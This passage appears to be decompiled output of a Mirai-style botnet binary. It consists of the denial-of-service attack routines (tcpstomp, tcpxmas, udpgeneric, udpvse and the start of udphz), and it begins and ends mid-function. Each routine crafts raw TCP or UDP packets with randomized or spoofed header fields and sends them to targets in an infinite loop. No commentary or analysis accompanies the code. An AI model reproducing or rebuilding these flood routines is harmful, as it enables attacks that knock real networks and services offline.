               (uVar11 & 1) << 8 | 0x50 | (uVar10 & 1) << 9 | (uVar9 & 1) << 10 | (uVar8 & 1) << 0xb
               | (uVar7 & 1) << 0xc | (uVar6 & 1) << 0xd |
               *(ushort *)(puVar20 + 0x20) & (ushort)DAT_00012e14;
          uVar12 = rand_next();
          if ((uVar8 & 0xff) != 0) {
            puVar20[0x21] = puVar20[0x21] | 8;
          }
          *(undefined2 *)(puVar20 + 0x22) = uVar12;
          rand_str(puVar20 + 0x28,uVar17);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      }
      uVar1 = DAT_00012e04;
      do {
        do {
          local_2c[0] = 0;
        } while (param_1 == 0);
        do {
          iVar19 = param_2 + local_2c[0] * 0x18;
          __buf = *(void **)((int)pvVar14 + local_2c[0] * 4);
          if (*(byte *)(iVar19 + 0x14) < 0x20) {
            uVar21 = ntohl(*(uint32_t *)(iVar19 + 0x10));
            uVar22 = rand_next();
            uVar21 = htonl(uVar21 + (uVar22 >> *(sbyte *)(param_2 + local_2c[0] * 0x18 + 0x14)));
            *(uint32_t *)((int)__buf + 0x10) = uVar21;
          }
          if (iVar18 == -1) {
            uVar23 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar23;
          }
          if (__hostshort == uVar1) {
            uVar12 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar12;
          }
          if (__hostshort_00 == uVar1) {
            uVar12 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar12;
          }
          if (__hostshort_01 == uVar1) {
            uVar12 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar12;
          }
          if (uVar15 == uVar1) {
            uVar23 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar23;
          }
          if (uVar16 == uVar1) {
            uVar23 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar23;
          }
          if (cVar5 != '\0') {
            rand_str((int)__buf + 0x28,uVar17);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar12 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar12;
          uVar13 = htons((uint16_t)(((uVar17 & 0xffff) + 0x14) * 0x10000 >> 0x10));
          uVar12 = checksum_tcpudp(__buf,(int)__buf + 0x14,uVar13,uVar17 + 0x14);
          __addr = (sockaddr *)(param_2 + local_2c[0] * 0x18);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          *(undefined2 *)((int)__buf + 0x24) = uVar12;
          sendto(__fd,__buf,uVar17 + 0x28,0x4000,__addr,0x10);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_method_tcpstomp @ 00012e18 ----

void attack_method_tcpstomp(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  char cVar10;
  ushort __hostshort;
  ushort __hostshort_00;
  uint16_t uVar11;
  undefined2 uVar12;
  void *pvVar13;
  void *pvVar14;
  int iVar15;
  int __fd;
  int iVar16;
  uint uVar17;
  uint32_t uVar18;
  undefined1 *puVar19;
  int iVar20;
  undefined4 uVar21;
  sockaddr *__addr;
  void *__buf;
  int iVar22;
  undefined8 uVar23;
  undefined8 uVar24;
  undefined1 *local_154;
  int local_150 [2];
  sockaddr local_148;
  sockaddr sStack_138;
  undefined1 auStack_128 [20];
  uint16_t local_114;
  byte local_107;
  
  iVar22 = DAT_000134ec + 0x12e30;
  pvVar13 = calloc(param_1,0x10);
  pvVar14 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  __hostshort = attack_get_opt_int(param_3,param_4,3,DAT_000134f0);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  __hostshort_00 = attack_get_opt_int(param_3,param_4,7,DAT_000134f0);
  bVar4 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar5 = attack_get_opt_int(param_3,param_4,0xc,1);
  bVar6 = attack_get_opt_int(param_3,param_4,0xd,1);
  bVar7 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar8 = attack_get_opt_int(param_3,param_4,0xf,0);
  bVar9 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar15 = attack_get_opt_int(param_3,param_4,0,0x300);
  cVar10 = attack_get_opt_int(param_3,param_4,1);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_150[0] = 1;
    iVar16 = setsockopt(__fd,0,3,local_150,4);
    if (iVar16 != -1) {
      local_150[0] = 0;
      if (param_1 != 0) {
        do {
          while (iVar16 = socket(2,1,0), iVar16 != -1) {
            uVar17 = fcntl(iVar16,3,0);
            fcntl(iVar16,4,uVar17 | 0x800);
            local_148.sa_family = 2;
            iVar20 = param_2 + local_150[0] * 0x18;
            uVar18 = *(uint32_t *)(iVar20 + 0x10);
            if (*(byte *)(iVar20 + 0x14) < 0x20) {
              uVar18 = ntohl(uVar18);
              uVar17 = rand_next();
              uVar18 = htonl(uVar18 + (uVar17 >> *(sbyte *)(param_2 + local_150[0] * 0x18 + 0x14)));
            }
            local_148.sa_data._2_4_ = uVar18;
            if (__hostshort_00 == DAT_000134f0) {
              local_148.sa_data._0_2_ = rand_next();
            }
            else {
              local_148.sa_data._0_2_ = htons(__hostshort_00);
            }
            connect(iVar16,&local_148,0x10);
            uVar23 = __time64(0);
            do {
              local_150[1] = 0x10;
              uVar17 = recvfrom(__fd,auStack_128,0x100,0x4000,&sStack_138,
                                (socklen_t *)(local_150 + 1));
              if (uVar17 == 0xffffffff) {
                return;
              }
              if (((sStack_138.sa_data._2_4_ == local_148.sa_data._2_4_) && (0x28 < uVar17)) &&
                 (local_114 == local_148.sa_data._0_2_)) {
                if ((local_107 & 0x12) == 0x12) {
                  *(undefined4 *)((int)pvVar13 + local_150[0] * 0x10) = sStack_138.sa_data._2_4_;
                  iVar16 = local_150[0] * 0x10;
                  uVar18 = ntohl(*(uint32_t *)(local_154 + 4));
                  iVar20 = local_150[0];
                  *(uint32_t *)((int)pvVar13 + iVar16 + 4) = uVar18;
                  uVar18 = ntohl(*(uint32_t *)(local_154 + 8));
                  iVar16 = local_150[0];
                  *(uint32_t *)((int)pvVar13 + iVar20 * 0x10 + 8) = uVar18;
                  *(undefined2 *)((int)pvVar13 + local_150[0] * 0x10 + 0xc) =
                       *(undefined2 *)(local_154 + 2);
                  *(undefined2 *)((int)pvVar13 + local_150[0] * 0x10 + 0xe) =
                       local_148.sa_data._0_2_;
                  puVar19 = (undefined1 *)malloc(iVar15 + 0x28);
                  *(undefined1 **)((int)pvVar14 + iVar16 * 4) = puVar19;
                  *puVar19 = 0x45;
                  puVar19[1] = uVar1;
                  uVar11 = htons((uint16_t)((uint)((iVar15 + 0x28) * 0x10000) >> 0x10));
                  *(uint16_t *)(puVar19 + 2) = uVar11;
                  uVar11 = htons(__hostshort);
                  puVar19[8] = uVar2;
                  local_154 = puVar19 + 0x14;
                  *(uint16_t *)(puVar19 + 4) = uVar11;
                  if (cVar3 != '\0') {
                    uVar11 = htons(0x4000);
                    *(uint16_t *)(puVar19 + 6) = uVar11;
                  }
                  puVar19[9] = 6;
                  *(undefined4 *)(puVar19 + 0xc) = **(undefined4 **)(iVar22 + DAT_000134f4);
                  *(ushort *)(puVar19 + 0x20) = *(ushort *)(puVar19 + 0x20) & 0xee0f | 0x1180;
                  *(undefined4 *)(puVar19 + 0x10) =
                       *(undefined4 *)((int)pvVar13 + local_150[0] * 0x10);
                  *(undefined4 *)(puVar19 + 0x14) =
                       *(undefined4 *)((int)pvVar13 + local_150[0] * 0x10 + 0xc);
                  uVar21 = *(undefined4 *)((int)pvVar13 + local_150[0] * 0x10 + 8);
                  *(undefined4 *)(puVar19 + 0x1c) =
                       *(undefined4 *)((int)pvVar13 + local_150[0] * 0x10 + 4);
                  *(undefined4 *)(puVar19 + 0x18) = uVar21;
                  uVar12 = rand_next();
                  *(undefined2 *)(puVar19 + 0x22) = uVar12;
                  puVar19[0x21] =
                       bVar9 & 1 | (bVar8 & 1) << 1 | (bVar7 & 1) << 2 | (bVar6 & 1) << 3 |
                       (bVar5 & 1) << 4 | (bVar4 & 1) << 5 | puVar19[0x21] & 0xc0;
                  rand_str(puVar19 + 0x28,iVar15);
                  goto LAB_00013328;
                }
                if ((local_107 & 5) != 0) break;
              }
              uVar24 = __time64(0);
            } while ((int)((int)((ulonglong)uVar24 >> 0x20) -
                          ((int)((ulonglong)uVar23 >> 0x20) + (uint)((uint)uVar24 < (uint)uVar23)))
                     < (int)(uint)((uint)uVar24 - (uint)uVar23 < 0xb));
            close(iVar16);
          }
LAB_00013328:
          local_150[0] = local_150[0] + 1;
        } while (local_150[0] < (int)param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_150[0] = 0;
          do {
            __buf = *(void **)((int)pvVar14 + local_150[0] * 4);
            if (__hostshort == DAT_000134f0) {
              uVar12 = rand_next();
              *(undefined2 *)((int)__buf + 4) = uVar12;
            }
            if (cVar10 != '\0') {
              rand_str((int)__buf + 0x28,iVar15);
            }
            *(undefined2 *)((int)__buf + 10) = 0;
            uVar12 = checksum_generic(__buf,0x14);
            iVar22 = *(int *)((int)pvVar13 + local_150[0] * 0x10 + 4);
            *(undefined2 *)((int)__buf + 10) = uVar12;
            *(int *)((int)pvVar13 + local_150[0] * 0x10 + 4) = iVar22 + 1;
            uVar11 = htons((uint16_t)iVar22);
            *(uint *)((int)__buf + 0x18) = (uint)uVar11;
            uVar11 = htons(*(uint16_t *)((int)pvVar13 + local_150[0] * 0x10 + 8));
            *(undefined2 *)((int)__buf + 0x24) = 0;
            *(uint *)((int)__buf + 0x1c) = (uint)uVar11;
            uVar11 = htons((uint16_t)(iVar15 + 0x14));
            uVar12 = checksum_tcpudp(__buf,(int)__buf + 0x14,uVar11,iVar15 + 0x14);
            __addr = (sockaddr *)(param_2 + local_150[0] * 0x18);
            *(undefined2 *)((int)__buf + 0x24) = uVar12;
            *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
            sendto(__fd,__buf,iVar15 + 0x28,0x4000,__addr,0x10);
            local_150[0] = local_150[0] + 1;
          } while (local_150[0] < (int)param_1);
        } while (param_1 != 0);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_method_tcpxmas @ 000134f8 ----

void attack_method_tcpxmas(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  char cVar10;
  ushort __hostshort;
  ushort __hostshort_00;
  uint16_t uVar11;
  undefined2 uVar12;
  void *pvVar13;
  void *pvVar14;
  int iVar15;
  int __fd;
  int iVar16;
  uint uVar17;
  uint32_t uVar18;
  undefined1 *puVar19;
  int iVar20;
  undefined4 uVar21;
  sockaddr *__addr;
  void *__buf;
  int iVar22;
  undefined8 uVar23;
  undefined8 uVar24;
  undefined1 *local_154;
  int local_150 [2];
  sockaddr local_148;
  sockaddr sStack_138;
  undefined1 auStack_128 [20];
  uint16_t local_114;
  byte local_107;
  
  iVar22 = DAT_00013bcc + 0x13510;
  pvVar13 = calloc(param_1,0x10);
  pvVar14 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  __hostshort = attack_get_opt_int(param_3,param_4,3,DAT_00013bd0);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  __hostshort_00 = attack_get_opt_int(param_3,param_4,7,DAT_00013bd0);
  bVar4 = attack_get_opt_int(param_3,param_4,0xb,1);
  bVar5 = attack_get_opt_int(param_3,param_4,0xc,1);
  bVar6 = attack_get_opt_int(param_3,param_4,0xd,1);
  bVar7 = attack_get_opt_int(param_3,param_4,0xe,1);
  bVar8 = attack_get_opt_int(param_3,param_4,0xf,1);
  bVar9 = attack_get_opt_int(param_3,param_4,0x10,1);
  iVar15 = attack_get_opt_int(param_3,param_4,0,0x300);
  cVar10 = attack_get_opt_int(param_3,param_4,1);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_150[0] = 1;
    iVar16 = setsockopt(__fd,0,3,local_150,4);
    if (iVar16 != -1) {
      local_150[0] = 0;
      if (param_1 != 0) {
        do {
          while (iVar16 = socket(2,1,0), iVar16 != -1) {
            uVar17 = fcntl(iVar16,3,0);
            fcntl(iVar16,4,uVar17 | 0x800);
            local_148.sa_family = 2;
            iVar20 = param_2 + local_150[0] * 0x18;
            uVar18 = *(uint32_t *)(iVar20 + 0x10);
            if (*(byte *)(iVar20 + 0x14) < 0x20) {
              uVar18 = ntohl(uVar18);
              uVar17 = rand_next();
              uVar18 = htonl(uVar18 + (uVar17 >> *(sbyte *)(param_2 + local_150[0] * 0x18 + 0x14)));
            }
            local_148.sa_data._2_4_ = uVar18;
            if (__hostshort_00 == DAT_00013bd0) {
              local_148.sa_data._0_2_ = rand_next();
            }
            else {
              local_148.sa_data._0_2_ = htons(__hostshort_00);
            }
            connect(iVar16,&local_148,0x10);
            uVar23 = __time64(0);
            do {
              local_150[1] = 0x10;
              uVar17 = recvfrom(__fd,auStack_128,0x100,0x4000,&sStack_138,
                                (socklen_t *)(local_150 + 1));
              if (uVar17 == 0xffffffff) {
                return;
              }
              if (((sStack_138.sa_data._2_4_ == local_148.sa_data._2_4_) && (0x28 < uVar17)) &&
                 (local_114 == local_148.sa_data._0_2_)) {
                if ((local_107 & 0x12) == 0x12) {
                  *(undefined4 *)((int)pvVar13 + local_150[0] * 0x10) = sStack_138.sa_data._2_4_;
                  iVar16 = local_150[0] * 0x10;
                  uVar18 = ntohl(*(uint32_t *)(local_154 + 4));
                  iVar20 = local_150[0];
                  *(uint32_t *)((int)pvVar13 + iVar16 + 4) = uVar18;
                  uVar18 = ntohl(*(uint32_t *)(local_154 + 8));
                  iVar16 = local_150[0];
                  *(uint32_t *)((int)pvVar13 + iVar20 * 0x10 + 8) = uVar18;
                  *(undefined2 *)((int)pvVar13 + local_150[0] * 0x10 + 0xc) =
                       *(undefined2 *)(local_154 + 2);
                  *(undefined2 *)((int)pvVar13 + local_150[0] * 0x10 + 0xe) =
                       local_148.sa_data._0_2_;
                  puVar19 = (undefined1 *)malloc(iVar15 + 0x28);
                  *(undefined1 **)((int)pvVar14 + iVar16 * 4) = puVar19;
                  *puVar19 = 0x45;
                  puVar19[1] = uVar1;
                  uVar11 = htons((uint16_t)((uint)((iVar15 + 0x28) * 0x10000) >> 0x10));
                  *(uint16_t *)(puVar19 + 2) = uVar11;
                  uVar11 = htons(__hostshort);
                  puVar19[8] = uVar2;
                  local_154 = puVar19 + 0x14;
                  *(uint16_t *)(puVar19 + 4) = uVar11;
                  if (cVar3 != '\0') {
                    uVar11 = htons(0x4000);
                    *(uint16_t *)(puVar19 + 6) = uVar11;
                  }
                  puVar19[9] = 6;
                  *(undefined4 *)(puVar19 + 0xc) = **(undefined4 **)(iVar22 + DAT_00013bd4);
                  *(ushort *)(puVar19 + 0x20) = *(ushort *)(puVar19 + 0x20) & 0xee0f | 0x1180;
                  *(undefined4 *)(puVar19 + 0x10) =
                       *(undefined4 *)((int)pvVar13 + local_150[0] * 0x10);
                  *(undefined4 *)(puVar19 + 0x14) =
                       *(undefined4 *)((int)pvVar13 + local_150[0] * 0x10 + 0xc);
                  uVar21 = *(undefined4 *)((int)pvVar13 + local_150[0] * 0x10 + 8);
                  *(undefined4 *)(puVar19 + 0x1c) =
                       *(undefined4 *)((int)pvVar13 + local_150[0] * 0x10 + 4);
                  *(undefined4 *)(puVar19 + 0x18) = uVar21;
                  uVar12 = rand_next();
                  *(undefined2 *)(puVar19 + 0x22) = uVar12;
                  puVar19[0x21] =
                       bVar9 & 1 | (bVar8 & 1) << 1 | (bVar7 & 1) << 2 | (bVar6 & 1) << 3 |
                       (bVar5 & 1) << 4 | (bVar4 & 1) << 5 | puVar19[0x21] & 0xc0;
                  rand_str(puVar19 + 0x28,iVar15);
                  goto LAB_00013a08;
                }
                if ((local_107 & 5) != 0) break;
              }
              uVar24 = __time64(0);
            } while ((int)((int)((ulonglong)uVar24 >> 0x20) -
                          ((int)((ulonglong)uVar23 >> 0x20) + (uint)((uint)uVar24 < (uint)uVar23)))
                     < (int)(uint)((uint)uVar24 - (uint)uVar23 < 0xb));
            close(iVar16);
          }
LAB_00013a08:
          local_150[0] = local_150[0] + 1;
        } while (local_150[0] < (int)param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_150[0] = 0;
          do {
            __buf = *(void **)((int)pvVar14 + local_150[0] * 4);
            if (__hostshort == DAT_00013bd0) {
              uVar12 = rand_next();
              *(undefined2 *)((int)__buf + 4) = uVar12;
            }
            if (cVar10 != '\0') {
              rand_str((int)__buf + 0x28,iVar15);
            }
            *(undefined2 *)((int)__buf + 10) = 0;
            uVar12 = checksum_generic(__buf,0x14);
            iVar22 = *(int *)((int)pvVar13 + local_150[0] * 0x10 + 4);
            *(undefined2 *)((int)__buf + 10) = uVar12;
            *(int *)((int)pvVar13 + local_150[0] * 0x10 + 4) = iVar22 + 1;
            uVar11 = htons((uint16_t)iVar22);
            *(uint *)((int)__buf + 0x18) = (uint)uVar11;
            uVar11 = htons(*(uint16_t *)((int)pvVar13 + local_150[0] * 0x10 + 8));
            *(undefined2 *)((int)__buf + 0x24) = 0;
            *(uint *)((int)__buf + 0x1c) = (uint)uVar11;
            uVar11 = htons((uint16_t)(iVar15 + 0x14));
            uVar12 = checksum_tcpudp(__buf,(int)__buf + 0x14,uVar11,iVar15 + 0x14);
            __addr = (sockaddr *)(param_2 + local_150[0] * 0x18);
            *(undefined2 *)((int)__buf + 0x24) = uVar12;
            *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
            sendto(__fd,__buf,iVar15 + 0x28,0x4000,__addr,0x10);
            local_150[0] = local_150[0] + 1;
          } while (local_150[0] < (int)param_1);
        } while (param_1 != 0);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_method_udpgeneric @ 00013bd8 ----

void attack_method_udpgeneric(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  char cVar4;
  ushort __hostshort;
  ushort __hostshort_00;
  ushort __hostshort_01;
  uint16_t __hostshort_02;
  uint16_t uVar5;
  undefined2 uVar6;
  void *pvVar7;
  uint uVar8;
  int iVar9;
  int __fd;
  int iVar10;
  undefined1 *puVar11;
  uint32_t uVar12;
  uint uVar13;
  undefined4 uVar14;
  uint uVar15;
  sockaddr *__addr;
  void *__buf;
  size_t local_4c;
  int local_2c [2];
  uint16_t __hostshort_03;
  
  pvVar7 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  __hostshort = attack_get_opt_int(param_3,param_4,3,DAT_00014148);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  __hostshort_00 = attack_get_opt_int(param_3,param_4,6,DAT_00014148);
  __hostshort_01 = attack_get_opt_int(param_3,param_4,7,DAT_00014148);
  uVar8 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar4 = attack_get_opt_int(param_3,param_4,1);
  iVar9 = attack_get_opt_int(param_3,param_4,0x19,
                             **(undefined4 **)(DAT_0001414c + 0x13cdc + DAT_00014150));
  __fd = socket(2,3,0x11);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar10 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar10 != -1) {
      uVar15 = DAT_00014154;
      if ((uVar8 & 0xffff) < DAT_00014154) {
        uVar15 = uVar8 & 0xffff;
      }
      local_2c[0] = 0;
      if (param_1 != 0) {
        __hostshort_02 = (uint16_t)((uVar15 + 0x1c) * 0x10000 >> 0x10);
        __hostshort_03 = (uint16_t)((uVar15 + 8) * 0x10000 >> 0x10);
        if (cVar3 == '\0') {
          do {
            iVar10 = local_2c[0];
            puVar11 = (undefined1 *)calloc(DAT_00014158,1);
            *(undefined1 **)((int)pvVar7 + iVar10 * 4) = puVar11;
            *puVar11 = 0x45;
            puVar11[1] = uVar1;
            uVar5 = htons(__hostshort_02);
            *(uint16_t *)(puVar11 + 2) = uVar5;
            uVar5 = htons(__hostshort);
            puVar11[8] = uVar2;
            puVar11[9] = 0x11;
            *(int *)(puVar11 + 0xc) = iVar9;
            uVar14 = *(undefined4 *)(param_2 + local_2c[0] * 0x18 + 0x10);
            *(uint16_t *)(puVar11 + 4) = uVar5;
            *(undefined4 *)(puVar11 + 0x10) = uVar14;
            uVar5 = htons(__hostshort_00);
            *(uint16_t *)(puVar11 + 0x14) = uVar5;
            uVar5 = htons(__hostshort_01);
            *(uint16_t *)(puVar11 + 0x16) = uVar5;
            uVar5 = htons(__hostshort_03);
            local_2c[0] = local_2c[0] + 1;
            *(uint16_t *)(puVar11 + 0x18) = uVar5;
          } while (local_2c[0] < (int)param_1);
        }
        else {
          do {
            iVar10 = local_2c[0];
            puVar11 = (undefined1 *)calloc(DAT_00014158,1);
            *(undefined1 **)((int)pvVar7 + iVar10 * 4) = puVar11;
            *puVar11 = 0x45;
            puVar11[1] = uVar1;
            uVar5 = htons(__hostshort_02);
            *(uint16_t *)(puVar11 + 2) = uVar5;
            uVar5 = htons(__hostshort);
            *(uint16_t *)(puVar11 + 4) = uVar5;
            puVar11[8] = uVar2;
            uVar5 = htons(0x4000);
            puVar11[9] = 0x11;
            uVar14 = *(undefined4 *)(param_2 + local_2c[0] * 0x18 + 0x10);
            *(int *)(puVar11 + 0xc) = iVar9;
            *(undefined4 *)(puVar11 + 0x10) = uVar14;
            *(uint16_t *)(puVar11 + 6) = uVar5;
            uVar5 = htons(__hostshort_00);
            *(uint16_t *)(puVar11 + 0x14) = uVar5;
            uVar5 = htons(__hostshort_01);
            *(uint16_t *)(puVar11 + 0x16) = uVar5;
            uVar5 = htons(__hostshort_03);
            local_2c[0] = local_2c[0] + 1;
            *(uint16_t *)(puVar11 + 0x18) = uVar5;
          } while (local_2c[0] < (int)param_1);
        }
      }
      uVar8 = DAT_00014148;
      local_4c = uVar15 + 0x1c;
      do {
        do {
          local_2c[0] = 0;
        } while (param_1 == 0);
        do {
          iVar10 = param_2 + local_2c[0] * 0x18;
          __buf = *(void **)((int)pvVar7 + local_2c[0] * 4);
          if (*(byte *)(iVar10 + 0x14) < 0x20) {
            uVar12 = ntohl(*(uint32_t *)(iVar10 + 0x10));
            uVar13 = rand_next();
            uVar12 = htonl(uVar12 + (uVar13 >> *(sbyte *)(param_2 + local_2c[0] * 0x18 + 0x14)));
            *(uint32_t *)((int)__buf + 0x10) = uVar12;
          }
          if (iVar9 == -1) {
            uVar14 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar14;
          }
          if (__hostshort == uVar8) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar6;
          }
          if (__hostshort_00 == uVar8) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar6;
          }
          if (__hostshort_01 == uVar8) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar6;
          }
          if (cVar4 != '\0') {
            rand_str((int)__buf + 0x1c,uVar15);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar6 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar6;
          *(undefined2 *)((int)__buf + 0x1a) = 0;
          uVar6 = checksum_tcpudp(__buf,(int)__buf + 0x14,*(undefined2 *)((int)__buf + 0x18),
                                  uVar15 + 8);
          __addr = (sockaddr *)(param_2 + local_2c[0] * 0x18);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          *(undefined2 *)((int)__buf + 0x1a) = uVar6;
          sendto(__fd,__buf,local_4c,0x4000,__addr,0x10);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_method_udpvse @ 0001415c ----

void attack_method_udpvse(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  char cVar4;
  ushort __hostshort;
  ushort __hostshort_00;
  ushort __hostshort_01;
  uint16_t uVar5;
  undefined2 uVar6;
  void *pvVar7;
  undefined4 uVar8;
  int __fd;
  int iVar9;
  undefined1 *puVar10;
  uint32_t uVar11;
  uint uVar12;
  undefined4 *puVar13;
  void *__buf;
  int iVar14;
  sockaddr *__addr;
  int local_30;
  int local_2c [2];
  
  iVar14 = DAT_00014554 + 0x14170;
  pvVar7 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  __hostshort = attack_get_opt_int(param_3,param_4,3,DAT_00014558);
  uVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,0);
  __hostshort_00 = attack_get_opt_int(param_3,param_4,6,DAT_00014558);
  __hostshort_01 = attack_get_opt_int(param_3,param_4,7,DAT_0001455c);
  table_unlock_val(0x14);
  uVar8 = table_retrieve_val(0x14,local_2c);
  __fd = socket(2,3,0x11);
  if (__fd != -1) {
    local_30 = 1;
    iVar9 = setsockopt(__fd,0,3,&local_30,4);
    if (iVar9 != -1) {
      local_30 = 0;
      uVar1 = DAT_00014558;
      if (param_1 != 0) {
        puVar13 = *(undefined4 **)(iVar14 + DAT_00014560);
        do {
          iVar14 = local_30;
          puVar10 = (undefined1 *)calloc(0x80,1);
          *(undefined1 **)((int)pvVar7 + iVar14 * 4) = puVar10;
          *puVar10 = 0x45;
          puVar10[1] = uVar2;
          uVar5 = htons((uint16_t)((uint)((local_2c[0] + 0x20) * 0x10000) >> 0x10));
          *(uint16_t *)(puVar10 + 2) = uVar5;
          uVar5 = htons(__hostshort);
          *(uint16_t *)(puVar10 + 4) = uVar5;
          puVar10[8] = uVar3;
          if (cVar4 != '\0') {
            uVar5 = htons(0x4000);
            *(uint16_t *)(puVar10 + 6) = uVar5;
          }
          puVar10[9] = 0x11;
          *(undefined4 *)(puVar10 + 0x10) = *(undefined4 *)(param_2 + local_30 * 0x18 + 0x10);
          *(undefined4 *)(puVar10 + 0xc) = *puVar13;
          uVar5 = htons(__hostshort_00);
          *(uint16_t *)(puVar10 + 0x14) = uVar5;
          uVar5 = htons(__hostshort_01);
          *(uint16_t *)(puVar10 + 0x16) = uVar5;
          uVar5 = htons((uint16_t)((uint)((local_2c[0] + 0xc) * 0x10000) >> 0x10));
          *(uint16_t *)(puVar10 + 0x18) = uVar5;
          *(undefined4 *)(puVar10 + 0x1c) = 0xffffffff;
          util_memcpy(puVar10 + 0x20,uVar8,local_2c[0]);
          local_30 = local_30 + 1;
          uVar1 = DAT_00014558;
        } while (local_30 < (int)param_1);
      }
      do {
        do {
          local_30 = 0;
        } while (param_1 == 0);
        do {
          iVar14 = param_2 + local_30 * 0x18;
          __buf = *(void **)((int)pvVar7 + local_30 * 4);
          if (*(byte *)(iVar14 + 0x14) < 0x20) {
            uVar11 = ntohl(*(uint32_t *)(iVar14 + 0x10));
            uVar12 = rand_next();
            uVar11 = htonl(uVar11 + (uVar12 >> *(sbyte *)(param_2 + local_30 * 0x18 + 0x14)));
            *(uint32_t *)((int)__buf + 0x10) = uVar11;
          }
          if (__hostshort == uVar1) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar6;
          }
          if (__hostshort_00 == uVar1) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar6;
          }
          if (__hostshort_01 == uVar1) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar6;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar6 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar6;
          *(undefined2 *)((int)__buf + 0x1a) = 0;
          uVar6 = checksum_tcpudp(__buf,(int)__buf + 0x14,*(undefined2 *)((int)__buf + 0x18),
                                  local_2c[0] + 0xc);
          __addr = (sockaddr *)(param_2 + local_30 * 0x18);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          *(undefined2 *)((int)__buf + 0x1a) = uVar6;
          sendto(__fd,__buf,local_2c[0] + 0x20,0x4000,__addr,0x10);
          local_30 = local_30 + 1;
        } while (local_30 < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_method_udphz @ 00014564 ----

void attack_method_udphz(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  char cVar4;
  ushort __hostshort;
  ushort __hostshort_00;
  ushort __hostshort_01;
  uint16_t uVar5;
  undefined2 uVar6;
  void *pvVar7;
  undefined4 uVar8;
  int __fd;
  int iVar9;
  undefined1 *puVar10;
  uint32_t uVar11;
  uint uVar12;
  undefined4 *puVar13;
  void *__buf;
  int iVar14;
  sockaddr *__addr;
  int local_30;
  int local_2c [2];
  
  iVar14 = DAT_0001495c + 0x14578;
  pvVar7 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  __hostshort = attack_get_opt_int(param_3,param_4,3,DAT_00014960);
  uVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,0);
